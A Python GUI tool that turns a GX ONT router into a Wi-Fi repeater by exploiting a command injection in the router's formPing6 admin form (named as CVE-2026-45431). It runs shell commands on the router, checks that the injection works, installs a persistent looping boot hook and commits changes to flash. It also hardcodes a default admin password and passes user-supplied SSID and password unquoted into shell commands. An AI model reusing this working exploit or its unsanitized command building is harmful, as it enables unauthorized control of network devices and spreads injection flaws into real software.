"""
GX ONT / EARTH-2022 Repeater Setup Tool
=======================================
Simple GUI to put a compatible router into repeater / WISP (client-mode) mode
using the router's own web administration interface.

Workflow (all through the router's own web API):
1. Login to the router's admin page -- captcha is read automatically.
2. Site survey: GET /admin/wlsurvey.asp to list nearby 2.4 GHz networks
   (SSID, channel, encryption) straight from the router.
3. You pick the upstream SSID to repeat and type its password.
4. Apply Repeater Patch (command injection via /boaform/admin/formPing6):
   - First, a harmless "echo" gate confirms the command injection still runs.
     On CVE-2026-45431-patched firmware it does not, so the tool ABORTS before
     changing anything and reports that the firmware is not patchable.
   - Disable 4-address WDS on the client/uplink interface (a4_enable=0) so the
     upstream AP accepts the repeater connection (verified, hard-fail if not).
   - Configure MBSSIB index 5 as the client uplink with your upstream SSID + PSK
     (WPA2 AES-only).
   - Commit to flash (mib commit cs).
   - Install a boot hook so the a4_enable fix survives reboot.

Your router's own Wi-Fi name/password (MBSSIB index 0) are left unchanged.

Requirements:
- Python 3 (standard library only: tkinter, socket, urllib, http.client, re, threading)
- Router reachable at its admin IP
- Your PC must use the source IP the router expects for admin login

Usage:
1. Connect your PC to the router's LAN (Wi-Fi or Ethernet).
2. Run: python repeater_tool.py
3. Fill in Router IP, Username, Password, Your PC source IP.
4. Click "Scan Networks (Router site survey)" to list nearby networks from the
   router itself. Pick one (or type the SSID manually).
5. Enter the Upstream Password for the selected network.
6. Click "Apply Repeater Patch".
7. Reboot the router to finalize the persistent fix.

WARNING: This changes your router's network settings. You may lose Wi-Fi
briefly. Have physical access to the router if something goes wrong.
DO NOT run Apply on a router that is already working unless you intend to
reconfigure it.
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import socket
import urllib.parse
import http.client
import re
import threading


def detect_local_ip(router_ip):
    """Return the local IP used to reach the router (no packets are sent)."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(3)
        s.connect((router_ip, 80))
        local = s.getsockname()[0]
        s.close()
        return local
    except Exception:
        return ""


class RepeaterTool(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("GX ONT Repeater Setup Tool")
        self.geometry("760x620")
        self.resizable(True, True)

        router_default = "192.168.1.250"
        self.defaults = {
            "router_ip": router_default,
            "router_user": "admin",
            "router_pass": "B43D0810AEF0",
            # DHCP can change the PC's address; ask the OS which local IP
            # actually routes to the router instead of hardcoding a stale one.
            "source_ip": detect_local_ip(router_default),
            "upstream_ssid": "",
            "upstream_psk": "",
        }

        self._dpi_awareness()
        self._build_ui()
        self.log("Ready. Captcha is auto-read from the router login page.")
        self.log("Use 'Scan Networks (Router site survey)' to list nearby 2.4 GHz networks.")
        self.log("Survey results come from the router itself (GET /admin/wlsurvey.asp).")

    # ------------------------------------------------------------------ UI
    def _dpi_awareness(self):
        try:
            from ctypes import windll
            windll.shcore.SetProcessDpiAwareness(1)
        except Exception:
            pass

    def _build_ui(self):
        pad = {"padx": 8, "pady": 4}

        # --- Router connection ---
        f = ttk.LabelFrame(self, text="Router Connection")
        f.pack(fill="x", **pad)

        ttk.Label(f, text="Router IP:").grid(row=0, column=0, sticky="e", **pad)
        self.ent_router_ip = ttk.Entry(f, width=20)
        self.ent_router_ip.insert(0, self.defaults["router_ip"])
        self.ent_router_ip.grid(row=0, column=1, sticky="w", **pad)

        ttk.Label(f, text="Username:").grid(row=0, column=2, sticky="e", **pad)
        self.ent_user = ttk.Entry(f, width=15)
        self.ent_user.insert(0, self.defaults["router_user"])
        self.ent_user.grid(row=0, column=3, sticky="w", **pad)

        ttk.Label(f, text="Password:").grid(row=1, column=0, sticky="e", **pad)
        self.ent_pass = ttk.Entry(f, width=15, show="*")
        self.ent_pass.insert(0, self.defaults["router_pass"])
        self.ent_pass.grid(row=1, column=1, sticky="w", **pad)

        ttk.Label(f, text="Your PC source IP:").grid(row=1, column=2, sticky="e", **pad)
        self.ent_src_ip = ttk.Entry(f, width=15)
        self.ent_src_ip.insert(0, self.defaults["source_ip"])
        self.ent_src_ip.grid(row=1, column=3, sticky="w", **pad)

        btn_detect = ttk.Button(f, text="Detect my IP", command=self.detect_my_ip)
        btn_detect.grid(row=2, column=3, sticky="w", padx=8, pady=2)
        ttk.Label(
            f, text="(the IP the router expects admin from)",
            font=("TkDefaultFont", 8),
        ).grid(row=2, column=2, sticky="w", padx=8, pady=2)

        # --- Site survey (router's own) ---
        f2 = ttk.LabelFrame(self, text="Site Survey (router's own 2.4 GHz scan)")
        f2.pack(fill="x", **pad)

        btn_scan = ttk.Button(f2, text="Scan Networks (Router)", command=self.scan_networks)
        btn_scan.grid(row=0, column=0, padx=8, pady=6)

        ttk.Label(f2, text="Upstream SSID:").grid(row=0, column=1, sticky="e", padx=8)
        self.ent_up_ssid = ttk.Entry(f2, width=32)
        self.ent_up_ssid.insert(0, self.defaults["upstream_ssid"])
        self.ent_up_ssid.grid(row=0, column=2, sticky="w", padx=8)

        ttk.Label(f2, text="Upstream Password:").grid(row=1, column=1, sticky="e", padx=8)
        self.ent_up_psk = ttk.Entry(f2, width=32, show="*")
        self.ent_up_psk.insert(0, self.defaults["upstream_psk"])
        self.ent_up_psk.grid(row=1, column=2, sticky="w", padx=8)

        # Discovered networks list
        ttk.Label(f2, text="Discovered:").grid(row=2, column=0, sticky="ne", padx=8, pady=2)
        self.survey_list = tk.Listbox(f2, height=5, width=60)
        self.survey_list.grid(row=2, column=1, columnspan=2, sticky="we", padx=8, pady=4)
        self.survey_list.bind("<<ListboxSelect>>", self._on_survey_select)
        self.survey_networks = []  # list of (ssid, bssid, channel, encrypt)

        ttk.Label(
            f2, text="Pick a network from the list, or type the SSID manually.",
            font=("TkDefaultFont", 8),
        ).grid(row=3, column=1, columnspan=2, sticky="w", padx=8, pady=1)

        # --- Safe state check (read-only) ---
        f3 = ttk.LabelFrame(self, text="Read-only state check (does not change the router)")
        f3.pack(fill="x", **pad)
        btn_state = ttk.Button(f3, text="Check current repeater state", command=self.check_state_threaded)
        btn_state.pack(side="left", padx=8, pady=6)
        ttk.Label(
            f3, text="Reads a4_enable and uplink MBSSIB idx5 (safe, no changes).",
            font=("TkDefaultFont", 8),
        ).pack(side="left", padx=8, pady=6)

        # --- Action buttons ---
        f4 = ttk.Frame(self)
        f4.pack(fill="x", **pad)

        self.btn_apply = ttk.Button(
            f4, text="Apply Repeater Patch", command=self.apply_patch_threaded
        )
        self.btn_apply.pack(side="left", padx=8, pady=8)

        btn_clear = ttk.Button(f4, text="Clear Log", command=self.clear_log)
        btn_clear.pack(side="left", padx=8, pady=8)

        # --- Log ---
        f5 = ttk.LabelFrame(self, text="Log")
        f5.pack(fill="both", expand=True, **pad)
        self.log_txt = scrolledtext.ScrolledText(f5, height=14, wrap="word")
        self.log_txt.pack(fill="both", expand=True, padx=6, pady=6)

        # --- Status ---
        self.status = tk.StringVar(value="Idle")
        ttk.Label(
            self, textvariable=self.status, relief="sunken", anchor="w"
        ).pack(fill="x", padx=4, pady=2)

    # ------------------------------------------------------------------ log
    def log(self, msg):
        self.log_txt.insert("end", msg + "\n")
        self.log_txt.see("end")
        self.update_idletasks()

    def clear_log(self):
        self.log_txt.delete("1.0", "end")

    # ------------------------------------------------------------------ helpers
    def detect_my_ip(self):
        router_ip = self.ent_router_ip.get().strip() or "192.168.1.250"
        local = detect_local_ip(router_ip)
        if local:
            self.ent_src_ip.delete(0, "end")
            self.ent_src_ip.insert(0, local)
            self.log(f"Detected source IP: {local}")
        else:
            self.log("Could not detect source IP automatically.")

    # ------------------------------------------------------------------ site survey
    def scan_networks(self):
        self.btn_apply.state(["!disabled"])  # keep apply enabled; user chooses
        threading.Thread(target=self._scan_thread, daemon=True).start()

    def _scan_thread(self):
        router_ip = self.ent_router_ip.get().strip()
        user = self.ent_user.get().strip()
        password = self.ent_pass.get().strip()
        src_ip = self.ent_src_ip.get().strip()
        if not all([router_ip, user, password, src_ip]):
            self.after(0, lambda: messagebox.showerror(
                "Missing info", "Fill Router IP, Username, Password, and Source IP first."))
            return
        try:
            eng = RepeaterEngine(router_ip, user, password, src_ip, "", "", self.log)
            eng.login()
            nets = eng.site_survey()
            self.after(0, lambda: self._show_survey(nets))
            self.after(0, lambda: self.log(f"Site survey done: {len(nets)} network(s) found."))
            self.after(0, lambda: self.status.set(f"Survey: {len(nets)} network(s)"))
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"Survey error: {e}"))
            self.after(0, lambda e=exc: messagebox.showerror("Site survey failed", str(e)))

    def _show_survey(self, nets):
        self.survey_list.delete(0, "end")
        self.survey_networks = nets
        if not nets:
            self.survey_list.insert("end", "(no networks found - type SSID manually)")
            return
        for ssid, bssid, channel, encrypt in nets:
            disp = f"{ssid:32s}  ch={channel:>3}  {encrypt}"
            self.survey_list.insert("end", disp)

    def _on_survey_select(self, evt):
        idx = self.survey_list.curselection()
        if not idx:
            return
        ssid = self.survey_networks[idx[0]][0]
        self.ent_up_ssid.delete(0, "end")
        self.ent_up_ssid.insert(0, ssid)
        self.log(f"Selected upstream SSID: {ssid}")

    # ------------------------------------------------------------------ read-only state check
    def check_state_threaded(self):
        threading.Thread(target=self._check_state_thread, daemon=True).start()

    def _check_state_thread(self):
        router_ip = self.ent_router_ip.get().strip()
        user = self.ent_user.get().strip()
        password = self.ent_pass.get().strip()
        src_ip = self.ent_src_ip.get().strip()
        if not all([router_ip, user, password, src_ip]):
            self.after(0, lambda: messagebox.showerror(
                "Missing info", "Fill Router IP, Username, Password, and Source IP first."))
            return
        try:
            eng = RepeaterEngine(router_ip, user, password, src_ip, "", "", self.log)
            eng.login()
            eng.check_state_readonly()
            self.after(0, lambda: self.status.set("Read-only state checked"))
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"State check error: {e}"))

    # ------------------------------------------------------------------ apply patch
    def apply_patch_threaded(self):
        self.btn_apply.state(["disabled"])
        threading.Thread(target=self._apply_thread, daemon=True).start()

    def _apply_thread(self):
        router_ip = self.ent_router_ip.get().strip()
        user = self.ent_user.get().strip()
        password = self.ent_pass.get().strip()
        src_ip = self.ent_src_ip.get().strip()
        up_ssid = self.ent_up_ssid.get().strip()
        up_psk = self.ent_up_psk.get().strip()

        if not all([router_ip, user, password, src_ip, up_ssid, up_psk]):
            self.after(0, lambda: messagebox.showerror(
                "Missing info",
                "Please fill: Router IP, Username, Password, Source IP, "
                "Upstream SSID, and Upstream Password."))
            self.after(0, lambda: self.btn_apply.state(["!disabled"]))
            return

        # Confirm before making changes
        self.after(0, lambda: self._confirm_and_apply(router_ip, user, password, src_ip, up_ssid, up_psk))

    def _confirm_and_apply(self, router_ip, user, password, src_ip, up_ssid, up_psk):
        ans = messagebox.askyesno(
            "Confirm Repeater Patch",
            f"This will reconfigure the router at {router_ip}:\n"
            f"  Upstream SSID: {up_ssid}\n"
            f"  Uplink: WPA2 AES client mode (MBSSIB idx 5)\n"
            f"  Disable 4-address WDS (a4_enable=0) + boot hook\n"
            f"  Commit to flash\n\n"
            f"Your router's own Wi-Fi (idx 0) is left unchanged.\n"
            f"You may lose Wi-Fi briefly. Continue?",
        )
        if not ans:
            self.btn_apply.state(["!disabled"])
            return
        # run the actual patch in a thread so the dialog returns
        threading.Thread(
            target=self._run_patch,
            args=(router_ip, user, password, src_ip, up_ssid, up_psk),
            daemon=True,
        ).start()

    def _run_patch(self, router_ip, user, password, src_ip, up_ssid, up_psk):
        try:
            eng = RepeaterEngine(router_ip, user, password, src_ip, up_ssid, up_psk, self.log)
            eng.login()
            # Hard gate: do not touch the router unless the diagnostic command
            # injection actually executes. Patched firmware (CVE-2026-45431)
            # ignores the injected command, and continuing would silently do
            # nothing while still showing "Success".
            if not eng.verify_injection():
                raise RuntimeError(
                    "Command injection is blocked on this router firmware "
                    "(CVE-2026-45431 is fixed). The repeater patch cannot be "
                    "applied on this firmware. No settings were changed."
                )
            eng.apply_a4_fix()
            eng.configure_uplink(up_ssid, up_psk)
            eng.persist_across_reboot()
            eng.commit()
            self.after(0, lambda: self.log("DONE. Repeater patch applied."))
            self.after(0, lambda: self.status.set("Patch applied - reboot router to finalize"))
            self.after(0, lambda: messagebox.showinfo(
                "Success",
                "Repeater patch applied!\n\n"
                f"Upstream SSID: {up_ssid}\n"
                "Your router's own Wi-Fi (index 0) is unchanged.\n\n"
                "Reboot the router to make the fix permanent."))
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"ERROR: {e}"))
            self.after(0, lambda e=exc: messagebox.showerror("Patch failed", str(e)))
        finally:
            self.after(0, lambda: self.btn_apply.state(["!disabled"]))


class RepeaterEngine:
    """Core logic: login via router web API, site survey, inject commands, patch."""

    def __init__(self, host, user, password, src_ip, up_ssid, up_psk, log_func):
        self.host = host
        self.user = user
        self.password = password
        self.src_ip = src_ip
        self.up_ssid = up_ssid
        self.up_psk = up_psk
        self.log = log_func

    # ---------------------------------------------------------------- http
    def _raw_post(self, path, body, referer=None, timeout=15):
        src = (self.src_ip, 0)
        conn = http.client.HTTPConnection(
            self.host, 80, timeout=timeout, source_address=src
        )
        headers = {
            "User-Agent": "Mozilla/5.0",
            "Content-Type": "application/x-www-form-urlencoded",
            "Connection": "close",
        }
        if referer:
            headers["Referer"] = f"http://{self.host}{referer}"
        conn.request("POST", path, body=body, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
        conn.close()
        return resp.status, dict(resp.getheaders()), data

    def _raw_get(self, path, timeout=12):
        src = (self.src_ip, 0)
        conn = http.client.HTTPConnection(
            self.host, 80, timeout=timeout, source_address=src
        )
        headers = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
        conn.request("GET", path, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
        conn.close()
        return resp.status, dict(resp.getheaders()), data

    # ---------------------------------------------------------------- login
    def login(self):
        self.log(f"Logging into http://{self.host}/admin/login.asp from {self.src_ip} ...")
        st, hd, body = self._raw_get("/admin/login.asp")
        text = body.decode("utf-8", "replace")
        m = re.search(r'code\s*=\s*"([^"]+)"', text)
        if not m:
            raise RuntimeError("Could not read captcha from login page")
        captcha = m.group(1)
        self.log(f"  Captcha auto-read: {captcha}")

        post = urllib.parse.urlencode({
            "username": self.user,
            "password": self.password,
            "captchaTextBox": captcha,
            "save": "Login",
            "submit-url": "/admin/login.asp",
        })
        st, hd, body = self._raw_post(
            "/boaform/admin/formLogin", post, referer="/admin/login.asp"
        )
        txt = body.decode("utf-8", "replace")
        if st == 301 and hd.get("Location") == "/":
            self.log("  Login OK")
            return
        # The router binds the admin session to the source IP; if a session is
        # already active from this PC, re-posting login reports "already logined".
        # That is fine - we are already authenticated.
        if "you have logined" in txt.lower() or "already logined" in txt.lower():
            self.log("  Already logged in (session active from this source IP)")
            return
        raise RuntimeError(f"Login failed: HTTP {st} - {txt[:200]}")

    # ---------------------------------------------------------------- site survey
    def site_survey(self):
        """Use the router's own WLAN site survey page to list nearby networks."""
        self.log("Fetching router site survey (GET /admin/wlsurvey.asp) ...")
        # Try to trigger a fresh scan via the page's refresh endpoint, then read results.
        try:
            body = urllib.parse.urlencode({
                "refresh": "1", "wlan_idx": "1",
                "submit-url": "/admin/wlsurvey.asp",
            })
            self._raw_post(
                "/boaform/admin/formWlSiteSurvey", body, referer="/admin/wlsurvey.asp"
            )
            self.log("  Scan refresh requested.")
        except Exception as e:
            self.log(f"  (refresh request skipped: {e})")

        st, hd, body = self._raw_get("/admin/wlsurvey.asp")
        txt = body.decode("utf-8", "replace")
        if len(txt) < 500 or "SSID" not in txt:
            raise RuntimeError(f"Site survey page not reachable (HTTP {st}, len {len(txt)})")

        nets = []
        # Each row: <tr> ... <td>SSID</td><td>BSSID</td><td>Channel</td>...<td>Encryption</td>
        rows = re.findall(r"<tr>(.*?)</tr>", txt, re.S)
        for row in rows:
            tds = re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)
            if len(tds) < 5:
                continue
            clean = [re.sub(r"<.*?>", "", t).strip() for t in tds]
            ssid = clean[0]
            bssid = clean[1] if len(clean) > 1 else ""
            channel = clean[2] if len(clean) > 2 else ""
            encrypt = clean[4] if len(clean) > 4 else ""
            if not ssid or ssid.lower() in ("ssid", ""):
                continue
            nets.append((ssid, bssid, channel, encrypt))
            self.log(f"  Survey: {ssid}  ch={channel}  {encrypt}")
        # de-duplicate preserving order
        seen = set()
        uniq = []
        for n in nets:
            if n[0] not in seen:
                seen.add(n[0])
                uniq.append(n)
        return uniq

    # ---------------------------------------------------------------- inject
    def inject(self, cmd, label=""):
        """Run a shell command on the router via its web command interface."""
        body = (
            "pingAddr=" + urllib.parse.quote(";" + cmd)
            + "&wanif=65535&submit-url=/admin/ping6.asp"
        )
        st, hd, data = self._raw_post(
            "/boaform/admin/formPing6", body, referer="/admin/ping6.asp"
        )
        txt = data.decode("utf-8", "replace")
        m = re.search(r"<pre>(.*?)(?:\n<form>|</pre>)", txt, re.S)
        output = m.group(1).strip() if m else txt[:300]
        self.log(f"  [{label}] {output[:220]}")
        return output

    # ---------------------------------------------------------------- read-only state check
    def check_state_readonly(self):
        self.log("Reading current repeater state (read-only) ...")
        self.inject("iwpriv wlan1-vxd get_mib a4_enable", "a4_enable")
        self.inject("mib get WLAN1_MBSSIB_TBL.5.ssid", "uplink SSID idx5")
        self.inject("mib get WLAN1_MBSSIB_TBL.5.wlanMode", "uplink wlanMode idx5")
        self.inject("mib get WLAN1_MBSSIB_TBL.0.ssid", "local AP SSID idx0")

    # ---------------------------------------------------------------- injection gate
    def verify_injection(self):
        """Confirm the /boaform/admin/formPing6 command injection executes.

        Sends a harmless `echo` and checks that our token comes back in the
        response. On CVE-2026-45431-patched firmware the command is not run,
        so the patch must not proceed.
        """
        # The token only appears after shell expansion, so a router that just
        # echoes the submitted address back cannot false-pass this check.
        token = "GXTOOL_INJECTION_OK_7f3a"
        out = self.inject(
            "echo GXTOOL_INJECTION_$(echo OK)_7f3a", "injection check"
        )
        ok = token in out
        if ok:
            self.log("  Injection check OK - firmware is patchable.")
        else:
            self.log("  Injection check FAILED - command did not execute (patched firmware).")
        return ok

    # ---------------------------------------------------------------- patch steps
    def apply_a4_fix(self):
        self.log("Applying repeater fix: disable 4-address WDS (a4_enable=0) ...")
        self.inject("iwpriv wlan1-vxd set_mib a4_enable=0", "a4_enable=0")
        out = self.inject("iwpriv wlan1-vxd get_mib a4_enable", "verify a4_enable")
        if "00  00  00  00" not in out:
            raise RuntimeError(
                "a4_enable=0 did not verify (unexpected output: %r). Aborting." % (out[:120],)
            )

    def configure_uplink(self, ssid, psk):
        self.log("Configuring client uplink (MBSSIB idx 5) to repeat upstream ...")
        # idx 5 = client uplink (wlanMode=1). WPA2 AES-only, matching proven config.
        self.inject("mib set WLAN1_MBSSIB_TBL.5.wlanMode 1", "set uplink wlanMode=1")
        self.inject(f"mib set WLAN1_MBSSIB_TBL.5.ssid {ssid}", "set uplink SSID")
        self.inject(f"mib set WLAN1_MBSSIB_TBL.5.wpaPSK {psk}", "set uplink PSK")
        self.inject("mib set WLAN1_MBSSIB_TBL.5.encrypt 4", "set uplink encrypt WPA2")
        self.inject("mib set WLAN1_MBSSIB_TBL.5.wpa2UnicastCipher 2", "set uplink cipher AES")
        self.log("  Uplink configured")

    def persist_across_reboot(self):
        self.log("Installing boot hook so the fix survives reboot ...")
        script = (
            "(while true;do /bin/iwpriv wlan1-vxd set_mib a4_enable=0 "
            ">/dev/null 2>&1;/bin/usleep 500000;done) &"
        )
        self.inject(f"echo '{script}' > /var/config/run_customized_sdk.sh", "write hook")
        self.inject("chmod 755 /var/config/run_customized_sdk.sh; sync", "chmod hook")
        self.log("  Boot hook installed")

    def commit(self):
        self.log("Committing settings to router flash ...")
        self.inject("mib commit cs", "mib commit cs")
        self.log("  Settings committed")


def main():
    app = RepeaterTool()
    app.mainloop()


if __name__ == "__main__":
    main()
